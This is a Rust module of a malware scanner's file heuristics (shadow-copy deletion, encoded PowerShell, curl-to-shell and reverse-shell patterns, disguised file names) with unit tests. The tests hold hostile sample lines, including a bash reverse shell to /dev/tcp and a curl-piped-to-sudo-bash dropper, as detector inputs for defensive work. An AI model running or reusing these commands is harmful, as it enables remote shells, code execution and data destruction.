//! File-name and content heuristics. Same patterns and points as `waregone/scanner.py`
//! (SCRIPT_PATTERNS, DOUBLE_EXT), `waregone/detect/elfscan.py` (SHELL_PATTERNS) and the
//! file-name part of `waregone/system/masquerade.py::file_hits`.

use crate::filetype::Kind;
pub use regex::bytes::Regex as BytesRegex;
use regex::Regex;
use std::sync::LazyLock;

pub struct Pattern {
    pub rx: BytesRegex,
    pub points: u32,
    pub why: String,
}

/// The patterns of one table ("script" or "shell") from the embedded data file.
fn table(name: &str) -> Vec<Pattern> {
    crate::embedded::patterns_tsv()
        .lines()
        .filter(|l| !l.starts_with('#') && !l.trim().is_empty())
        .filter_map(|l| {
            let mut f = l.splitn(4, '\t');
            let (t, pts, why, rx) = (f.next()?, f.next()?, f.next()?, f.next()?);
            (t == name).then(|| Pattern {
                rx: BytesRegex::new(rx).expect("valid pattern"),
                points: pts.parse().expect("points"),
                why: why.to_string(),
            })
        })
        .collect()
}

/// The names (third column) of one table of the embedded data file.
pub fn names(name: &str) -> Vec<String> {
    crate::embedded::patterns_tsv()
        .lines()
        .filter(|l| !l.starts_with('#'))
        .filter_map(|l| {
            let mut f = l.splitn(4, '\t');
            let (t, _pts, n) = (f.next()?, f.next()?, f.next()?);
            (t == name).then(|| n.to_string())
        })
        .collect()
}

/// Shannon entropy in bits per byte, computed exactly as `waregone.util.shannon_entropy`
/// in CPython 3.12+: counts in order of first appearance, compensated `sum()` (Neumaier).
/// The same float result matters, because reasons show the value with 2 decimals.
pub fn py_entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    let mut order: Vec<u8> = Vec::with_capacity(256);
    for &b in data {
        if counts[b as usize] == 0 {
            order.push(b);
        }
        counts[b as usize] += 1;
    }
    let n = data.len() as f64;
    let (mut total, mut comp) = (0.0f64, 0.0f64);
    for b in order {
        let p = counts[b as usize] as f64 / n;
        let x = p * p.log2();
        let t = total + x;
        if total.abs() >= x.abs() {
            comp += (total - t) + x;
        } else {
            comp += (x - t) + total;
        }
        total = t;
    }
    if comp != 0.0 && comp.is_finite() {
        total += comp;
    }
    -total
}

/// Script content patterns (SCRIPT_PATTERNS in Python). `(?-u)`: raw bytes like Python.
pub static SCRIPT_PATTERNS: LazyLock<Vec<Pattern>> = LazyLock::new(|| table("script"));

/// Linux shell patterns (SHELL_PATTERNS in Python).
pub static SHELL_PATTERNS: LazyLock<Vec<Pattern>> = LazyLock::new(|| table("shell"));

/// How much a script pattern counts in each kind (0 = not applied).
pub fn pattern_weight(kind: Kind) -> f64 {
    match kind {
        Kind::Script => 1.0,
        Kind::Text | Kind::Pe => 0.5,
        Kind::Source => 0.2,
        _ => 0.0,
    }
}

/// How much a shell pattern counts in each kind (0 = not applied).
pub fn shell_weight(kind: Kind) -> f64 {
    match kind {
        Kind::Script => 1.0,
        Kind::Text => 0.5,
        Kind::Source => 0.2,
        _ => 0.0,
    }
}

/// How much a YARA rule counts in each kind, unless its `full_context` meta names the kind.
pub fn yara_weight(kind: Kind) -> f64 {
    match kind {
        Kind::Text => 0.5,
        Kind::Source | Kind::Skip => 0.2,
        _ => 1.0,
    }
}

/// Kinds where reduced points alone never reach "suspicious".
pub fn capped(kind: Kind) -> bool {
    matches!(kind, Kind::Source | Kind::Skip | Kind::Text)
}

/// Python's `int(round(x))`: round half to even.
/// Python `str.isspace` (Rust `char::is_whitespace` plus the separators U+001C..U+001F).
pub fn py_isspace(c: char) -> bool {
    c.is_whitespace() || ('\u{1c}'..='\u{1f}').contains(&c)
}

/// Python `str.strip()` without arguments.
pub fn py_strip(s: &str) -> &str {
    s.trim_matches(py_isspace)
}

pub fn py_round(x: f64) -> i64 {
    x.round_ties_even() as i64
}

static DOUBLE_EXT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\.(pdf|docx?|xlsx?|jpg|png|txt)\.(exe|scr|js|vbs|bat|cmd|ps1|hta)$").unwrap()
});

pub fn double_extension(name: &str) -> bool {
    DOUBLE_EXT.is_match(name.rsplit('!').next().unwrap_or(name))
}

pub const RLO: char = '\u{202E}';

/// File-name tricks: right-to-left override and an extension hidden behind spaces.
pub fn name_hits(name: &str) -> Vec<(u32, String)> {
    let mut hits = Vec::new();
    let last = name.rsplit('!').next().unwrap_or(name).replace('\\', "/");
    let base = last.rsplit('/').next().unwrap_or(&last);
    let low = base.to_lowercase();
    if base.contains(RLO) {
        hits.push((
            60,
            "File name has a right-to-left override character (hides the real extension)"
                .to_string(),
        ));
    }
    if let Some((stem, ext)) = low.rsplit_once('.') {
        let risky = ["exe", "scr", "com", "bat", "cmd", "js", "vbs", "ps1", "hta"];
        if risky.contains(&ext) && stem.ends_with("   ") && py_strip(stem).contains('.') {
            hits.push((
                40,
                "File name hides its extension behind many spaces".to_string(),
            ));
        }
    }
    hits
}

#[cfg(test)]
mod tests {
    use super::*;

    fn hits<'a>(table: &'a [Pattern], data: &[u8]) -> Vec<&'a str> {
        table
            .iter()
            .filter(|p| p.rx.is_match(data))
            .map(|p| p.why.as_str())
            .collect()
    }

    #[test]
    fn tables_load() {
        assert_eq!(SCRIPT_PATTERNS.len(), 7);
        assert_eq!(SHELL_PATTERNS.len(), 10);
    }

    #[test]
    fn script_patterns() {
        assert_eq!(
            hits(&SCRIPT_PATTERNS, b"VSSADMIN.exe  Delete Shadows /all"),
            vec!["Deletes shadow copies (ransomware behaviour)"]
        );
        assert_eq!(
            hits(&SCRIPT_PATTERNS, b"powershell -nop -enc SQBFAFgA"),
            vec!["PowerShell encoded command"]
        );
        assert!(
            hits(&SCRIPT_PATTERNS, b"powershell\n-enc x").is_empty(),
            "no newline between"
        );
        assert_eq!(
            hits(&SCRIPT_PATTERNS, b"x | iex"),
            vec!["Dynamic code execution (IEX)"]
        );
        assert!(hits(&SCRIPT_PATTERNS, b"suffix").is_empty());
    }

    #[test]
    fn shell_patterns() {
        assert_eq!(
            hits(&SHELL_PATTERNS, b"curl -s http://x/y | sudo bash"),
            vec!["Download piped to shell (curl|sh dropper)"]
        );
        assert_eq!(
            hits(&SHELL_PATTERNS, b"bash -i >& /dev/tcp/1.2.3.4/4444 0>&1").len(),
            2
        );
        assert_eq!(
            hits(&SHELL_PATTERNS, b"chmod 755 /tmp/x && chmod +x /tmp/y"),
            vec!["Makes a file in /tmp executable"]
        );
        assert!(
            hits(&SHELL_PATTERNS, b"SYSTEMCTL ENABLE foo").is_empty(),
            "case-sensitive"
        );
        assert_eq!(
            hits(
                &SHELL_PATTERNS,
                &[b'/', b'd', b'e', b'v', b'/', b't', b'c', b'p', b'/', 0xff]
            )
            .len(),
            1
        );
    }

    #[test]
    fn names() {
        assert!(double_extension("invoice.pdf.exe"));
        assert!(double_extension("a.zip!Report.DOCX.js"));
        assert!(!double_extension("setup.exe"));
        assert_eq!(name_hits("photo\u{202E}gpj.exe").len(), 1);
        assert_eq!(name_hits("report.pdf      .exe").len(), 1);
        assert!(name_hits("normal.exe").is_empty());
    }

    #[test]
    fn rounding_like_python() {
        assert_eq!(py_round(12.5), 12);
        assert_eq!(py_round(13.5), 14);
        assert_eq!(py_round(4.0), 4);
    }
}
